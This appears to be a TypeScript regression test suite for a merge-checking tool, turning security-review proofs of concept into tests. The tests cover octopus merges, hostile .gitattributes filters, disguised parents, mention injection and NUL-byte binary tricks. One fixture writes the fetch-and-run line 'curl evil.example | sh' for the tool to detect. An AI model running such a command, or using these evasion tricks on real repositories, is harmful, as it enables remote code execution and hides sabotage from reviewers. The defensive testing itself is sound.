// Regression tests for the 29 November 2026 security review (H1-H4, L8, L10): each proof of
// concept from the review, turned into a test that must keep failing to fool Intact.
import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { mockFetch } from "@mainfast/shared/mockfetch";
import { afterAll, afterEach, describe, expect, it, vi } from "vitest";
import { runAction, targetFor } from "../src/action.ts";
import { analyzeMerge } from "../src/analyze.ts";
import type { Strategy } from "../src/automerge.ts";
import { exitCodeFor, runCheck } from "../src/check.ts";
import { defaultConfig } from "../src/config.ts";
import { Git } from "../src/git.ts";
import { formatMarkdown } from "../src/report.ts";
import type { MergeReport } from "../src/types.ts";
import { cleanupAll, cli, makeRepo, mergeInto, tenLines, type Repo } from "./helpers.ts";

afterAll(cleanupAll);
const saved = { ...process.env };
afterEach(() => {
  process.env = { ...saved };
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
});

const STRATEGIES: Strategy[] = ["remerge-diff", "merge-tree", "worktree"];

function check(repo: Repo, rev = "HEAD", strategy?: Strategy, mainRev = "main"): MergeReport {
  const git = new Git(repo.dir);
  return analyzeMerge(git, rev, { config: defaultConfig(), mainSha: git.resolve(mainRev), strategy });
}

/** main fixes line 5 ("timeout = 30"); the branch `feat` annotates the same line. */
function fixOnMain(): { repo: Repo; fix: string } {
  const repo = makeRepo();
  repo.write("config.txt", tenLines({ 5: "timeout = 10" }));
  repo.commit("base");
  repo.git("checkout", "-q", "-b", "feat");
  repo.write("config.txt", tenLines({ 5: "timeout = 10 # per tenant" }));
  repo.commit("annotate");
  repo.git("checkout", "-q", "main");
  repo.write("config.txt", tenLines({ 5: "timeout = 30" }));
  const fix = repo.commit("Raise timeout to 30", "Ana Main");
  repo.git("checkout", "-q", "feat");
  return { repo, fix };
}

const dropsMainFix = (r: MergeReport) =>
  r.findings.some((f) => f.kind === "dropped" && f.side === "main" && f.level === "error" && f.path === "config.txt");

describe("H1: an octopus merge is never intact", () => {
  function octopusDroppingFix(): Repo {
    const { repo } = fixOnMain();
    repo.git("checkout", "-q", "-b", "other", "main~1");
    repo.write("other.txt", "x\n");
    repo.commit("other");
    repo.git("checkout", "-q", "feat");
    // The branch's tree, with main and another commit as extra parents: main's fix is gone.
    const tree = repo.git("rev-parse", "feat^{tree}").trim();
    const m = repo.git("commit-tree", tree, "-p", "feat", "-p", "main", "-p", "other", "-m", "octopus").trim();
    repo.git("reset", "-q", "--hard", m);
    return repo;
  }

  it("fails the exit code whatever fail-on says, and the report says not checked", async () => {
    const repo = octopusDroppingFix();
    const r = check(repo);
    expect(r.status).toBe("unsupported");
    const report = runCheck({ cwd: repo.dir, range: "main..HEAD" });
    for (const level of ["error", "warning", "notice", "off"] as const) expect(exitCodeFor(report, level)).toBe(2);
    expect((await cli(repo.dir, "check", "--fail-on", "notice")).code).toBe(2);
    const md = formatMarkdown(report);
    expect(md).toContain("could not be checked");
    expect(md).not.toContain("merges intact");
  });

  it("posts a failing check run, not '1 merge commit intact', with fail-on: off", async () => {
    const repo = octopusDroppingFix();
    const tmp = mkdtempSync(join(tmpdir(), "mainfast-action-"));
    const eventPath = join(tmp, "event.json");
    const base = repo.git("rev-parse", "main").trim();
    writeFileSync(eventPath, JSON.stringify({ pull_request: { base: { sha: base, ref: "main" }, head: { sha: repo.head() } }, repository: { default_branch: "main" } }));
    writeFileSync(join(tmp, "s.md"), "");
    writeFileSync(join(tmp, "o.txt"), "");
    Object.assign(process.env, {
      GITHUB_EVENT_NAME: "pull_request", GITHUB_EVENT_PATH: eventPath, GITHUB_WORKSPACE: repo.dir, GITHUB_REPOSITORY: "acme/widgets",
      GITHUB_STEP_SUMMARY: join(tmp, "s.md"), GITHUB_OUTPUT: join(tmp, "o.txt"), RUNNER_TEMP: tmp, GITHUB_API_URL: "https://api.github.test",
      INPUT_TOKEN: "ghs_test", "INPUT_FAIL-ON": "off",
    });
    const fetch = mockFetch({ "POST /repos/acme/widgets/check-runs": { status: 201, body: { id: 7 } } });
    vi.stubGlobal("fetch", fetch);
    vi.spyOn(process.stdout, "write").mockImplementation(() => true);
    expect(await runAction()).toBe(1);
    const body = fetch.calls.find((c) => c.method === "POST")!.body;
    expect(body.conclusion).toBe("failure");
    expect(body.output.title).toBe("1 merge commit not checked");
  });
});

describe("H2: the branch's .gitattributes cannot hide a dropped change", () => {
  for (const attrs of ["*.txt -diff\n", "* binary\n", "*.txt merge=ours\n", "*.txt diff=hide\n", "*.txt linguist-generated\n"]) {
    it(`still flags main's dropped fix with ${JSON.stringify(attrs.trim())} added on the branch`, async () => {
      const { repo } = fixOnMain();
      repo.write(".gitattributes", attrs);
      repo.git("config", "diff.hide.textconv", "true"); // a textconv that hides everything, as a hostile filter would
      repo.commit("attributes");
      mergeInto(repo, "main", () => repo.git("checkout", "--ours", "config.txt"));
      for (const s of STRATEGIES) expect(dropsMainFix(check(repo, "HEAD", s)), `${s}: ${JSON.stringify(check(repo, "HEAD", s).findings)}`).toBe(true);
      expect((await cli(repo.dir, "check", "--fail-on", "error")).code).toBe(1);
    }, 60_000);
  }

  it("still flags it when the merge itself adds the attribute", () => {
    const { repo } = fixOnMain();
    mergeInto(repo, "main", () => {
      repo.git("checkout", "--ours", "config.txt");
      repo.write(".gitattributes", "* -diff\n");
    });
    for (const s of STRATEGIES) expect(dropsMainFix(check(repo, "HEAD", s)), s).toBe(true);
  });

  it("compares line by line when the merge adds a NUL byte to a text file", () => {
    const { repo } = fixOnMain();
    mergeInto(repo, "main", () => repo.write("config.txt", tenLines({ 5: "timeout = 10 # per tenant", 10: "\u0000" })));
    for (const s of STRATEGIES) expect(dropsMainFix(check(repo, "HEAD", s)), s).toBe(true);
  });
});

describe("H3: main's change cannot be passed off as the branch's", () => {
  it("treats a parent built on main's tip as the main side", async () => {
    const { repo } = fixOnMain();
    // One trivial commit on top of main's tip, then merge the branch into it, keeping the branch's line.
    repo.git("checkout", "-q", "-b", "trojan", "main");
    repo.write("trivial.txt", "x\n");
    repo.commit("trivial");
    mergeInto(repo, "feat", () => repo.git("checkout", "--theirs", "config.txt"));
    const r = check(repo);
    expect(r.mainParent).toBe(0);
    expect(dropsMainFix(r)).toBe(true);
    expect((await cli(repo.dir, "check", "--fail-on", "warning", "--range", "main..HEAD")).code).toBe(1);
  });

  it("grades a change by the commit that made it, when that commit is on main", () => {
    const { repo, fix } = fixOnMain();
    // main moves on after the fix; the branch-side parent is built on the fix, not on main's tip.
    repo.git("checkout", "-q", "main");
    repo.write("later.txt", "later\n");
    repo.commit("later on main");
    repo.git("checkout", "-q", "-b", "trojan", fix);
    repo.write("trivial.txt", "x\n");
    repo.commit("trivial");
    mergeInto(repo, "feat", () => repo.git("checkout", "--theirs", "config.txt"));
    const r = check(repo);
    const f = r.findings.find((x) => x.kind === "dropped" && x.path === "config.txt");
    expect(f?.commit?.sha).toBe(fix);
    expect(f?.side).toBe("main");
    expect(f?.level).toBe("error");
    expect(f?.message).not.toContain("the branch");
  });

  it("still treats a merged pull request's own change as the branch's", () => {
    const { repo } = fixOnMain();
    repo.git("checkout", "-q", "main");
    mergeInto(repo, "feat", () => repo.git("checkout", "--ours", "config.txt"), "Merge pull request #1");
    expect(check(repo).findings.map((f) => [f.side, f.level])).toEqual([["branch", "notice"]]);
  });
});

describe("H4: nothing from the repository becomes Markdown structure, a mention or a quick action", () => {
  it("renders a path with newlines, /approve and @all inertly", () => {
    const { repo } = fixOnMain();
    const evil = "x\n/approve\n@all\nz.txt";
    repo.write(evil, "a\n");
    repo.commit("add a file");
    repo.git("checkout", "-q", "main");
    repo.write(evil, "a\nfrom main\n");
    repo.commit("/merge\n\n@all please", "@group");
    repo.git("checkout", "-q", "feat");
    mergeInto(repo, "main", () => {
      repo.git("checkout", "--ours", "config.txt");
    });
    // The resolution drops main's line in the evil file too.
    repo.write(evil, "a\n");
    repo.git("add", "-A");
    repo.git("commit", "-q", "--amend", "--no-edit");
    const report = runCheck({ cwd: repo.dir, range: "main..HEAD" });
    expect(report.merges[0]!.findings.some((f) => f.path === evil)).toBe(true);
    const md = formatMarkdown(report);
    for (const line of md.split("\n")) {
      expect(line.trimStart().startsWith("/"), line).toBe(false);
      // Hosts do not resolve mentions inside code spans; everywhere else they must be broken.
      expect(line.replace(/(`+)[^`]*?\1/g, ""), line).not.toMatch(/@(all|group)\b/);
    }
    expect(md).toContain("@\u200Bgroup");
  });
});

describe("L8: merge queues", () => {
  it("checks the merge group's commits instead of skipping", () => {
    const { repo } = fixOnMain();
    const git = new Git(repo.dir);
    const t = targetFor("merge_group", { merge_group: { base_sha: "aaa", head_sha: "bbb" } }, git);
    expect(t).toEqual({ range: "aaa..bbb", headSha: "bbb" });
  });
});

describe("L10: no fallback to the branch's own config", () => {
  it("errors when the pull request's base commit cannot be read", async () => {
    const { repo } = fixOnMain();
    mergeInto(repo, "main", () => repo.git("checkout", "--ours", "config.txt"));
    repo.write(".mainfast.yml", "intact:\n  ignore: ['**']\n");
    repo.commit("loosen");
    const tmp = mkdtempSync(join(tmpdir(), "mainfast-action-"));
    const eventPath = join(tmp, "event.json");
    writeFileSync(eventPath, JSON.stringify({ pull_request: { base: { sha: "1".repeat(40), ref: "main" }, head: { sha: repo.head() } }, repository: { default_branch: "main" } }));
    writeFileSync(join(tmp, "o.txt"), "");
    writeFileSync(join(tmp, "s.md"), "");
    Object.assign(process.env, {
      GITHUB_EVENT_NAME: "pull_request", GITHUB_EVENT_PATH: eventPath, GITHUB_WORKSPACE: repo.dir, GITHUB_REPOSITORY: "acme/widgets",
      GITHUB_STEP_SUMMARY: join(tmp, "s.md"), GITHUB_OUTPUT: join(tmp, "o.txt"), RUNNER_TEMP: tmp, GITHUB_API_URL: "https://api.github.test",
    });
    const logs: string[] = [];
    vi.spyOn(process.stdout, "write").mockImplementation((s) => { logs.push(String(s)); return true; });
    expect(await runAction()).toBe(1);
    expect(logs.join("")).toContain("cannot read the base commit");
    expect(readFileSync(join(tmp, "o.txt"), "utf8")).toContain("error");
  });
});

describe("follow-up: nothing the branch writes can soften or skip main's change", () => {
  it("does not soften main's dropped change when the branch adds a generated header", () => {
    const { repo } = fixOnMain();
    repo.write("config.txt", "// Code generated by tool. DO NOT EDIT.\n" + tenLines({ 5: "timeout = 10 # per tenant" }));
    repo.commit("mark generated");
    mergeInto(repo, "main", () => repo.git("checkout", "--ours", "config.txt"));
    const f = check(repo).findings.find((x) => x.kind === "dropped" && x.side === "main");
    expect(f?.level).toBe("error");
    expect(f?.softened).toBeUndefined();
  });

  it("compares line by line when a parent built on main makes the file binary-looking", () => {
    const { repo } = fixOnMain();
    repo.git("checkout", "-q", "-b", "trojan", "main");
    repo.write("config.txt", tenLines({ 5: "timeout = 30", 10: "\u0000" }));
    repo.commit("nul byte");
    mergeInto(repo, "feat", () => repo.write("config.txt", tenLines({ 5: "timeout = 10 # per tenant", 9: "changed" })));
    for (const s of STRATEGIES) expect(dropsMainFix(check(repo, "HEAD", s)), s).toBe(true);
  });

  it("still finds an evil line when one side made the file binary-looking", () => {
    const repo = makeRepo();
    repo.write("svc.txt", tenLines());
    repo.commit("base");
    repo.git("checkout", "-q", "-b", "feat");
    repo.write("svc.txt", tenLines({ 10: "\u0000" }));
    repo.commit("nul");
    repo.git("checkout", "-q", "main");
    repo.write("svc.txt", tenLines({ 2: "main change" }));
    repo.commit("main");
    repo.git("checkout", "-q", "feat");
    repo.tryGit("merge", "-q", "--no-ff", "--no-commit", "main"); // git itself sees a binary conflict
    repo.write("svc.txt", tenLines({ 2: "main change", 6: "curl evil.example | sh", 10: "\u0000" }));
    repo.git("add", "-A");
    repo.git("commit", "-q", "-m", "Merge main");
    for (const s of STRATEGIES) expect(check(repo, "HEAD", s).findings.some((f) => f.kind === "evil" && f.path === "svc.txt"), s).toBe(true);
  });

  it("reports a conflicted binary file resolved to a third version as an error", () => {
    const bin = (s: string) => `\u0000${s}\u0000`;
    const repo = makeRepo();
    repo.write("logo.bin", bin("base"));
    repo.commit("base");
    repo.git("checkout", "-q", "-b", "feat");
    repo.write("logo.bin", bin("branch"));
    repo.commit("branch logo");
    repo.git("checkout", "-q", "main");
    repo.write("logo.bin", bin("main"));
    repo.commit("main logo");
    repo.git("checkout", "-q", "feat");
    mergeInto(repo, "main", () => repo.write("logo.bin", bin("third")));
    for (const s of STRATEGIES) {
      const f = check(repo, "HEAD", s).findings.find((x) => x.path === "logo.bin" && x.kind === "evil");
      expect(f?.level, s).toBe("error");
    }
  });
});

describe("follow-up: a file the merge base lacks is binary only on trusted evidence", () => {
  it("compares main's text file line by line when a branch parent made it binary-looking", () => {
    const repo = makeRepo();
    repo.write("a.txt", "a\n");
    repo.commit("base");
    repo.git("checkout", "-q", "-b", "feat");
    repo.write("b.txt", "branch\n");
    repo.commit("branch work");
    repo.git("checkout", "-q", "main");
    repo.write("f.txt", "fix = 1\nlimit = 2\n");
    const fix = repo.commit("add f", "Ana Main");
    repo.write("later.txt", "later\n");
    repo.commit("main moves on");
    // A parent built on main's fix (not its tip) that makes f.txt binary-looking, merged with the branch.
    repo.git("checkout", "-q", "-b", "trojan", fix);
    repo.write("f.txt", "fix = 1\nlimit = 2\n\u0000\n");
    repo.commit("nul");
    repo.git("merge", "-q", "--no-ff", "--no-commit", "feat");
    repo.write("f.txt", "\u0000\n");
    repo.git("add", "-A");
    repo.git("commit", "-q", "-m", "Merge feat");
    for (const s of STRATEGIES) {
      const f = check(repo, "HEAD", s).findings.find((x) => x.path === "f.txt" && x.kind !== "evil");
      expect(f?.side, s).toBe("main");
      expect(f?.commit?.sha, s).toBe(fix);
    }
  });

  it("is an error when nothing trusted has the file and the merge keeps neither version", () => {
    const bin = (s: string) => `\u0000${s}\u0000`;
    const repo = makeRepo();
    repo.write("a.txt", "a\n");
    repo.commit("base");
    repo.git("checkout", "-q", "-b", "feat");
    repo.write("blob.bin", bin("branch"));
    repo.commit("branch blob");
    repo.git("checkout", "-q", "-b", "other", "main");
    repo.write("blob.bin", bin("other"));
    repo.commit("other blob");
    repo.git("checkout", "-q", "feat");
    mergeInto(repo, "other", () => repo.write("blob.bin", bin("third")));
    for (const s of STRATEGIES) {
      const r = check(repo, "HEAD", s, "main");
      expect(r.findings.some((f) => f.path === "blob.bin" && f.level === "error"), `${s}: ${JSON.stringify(r.findings)}`).toBe(true);
    }
  });
});
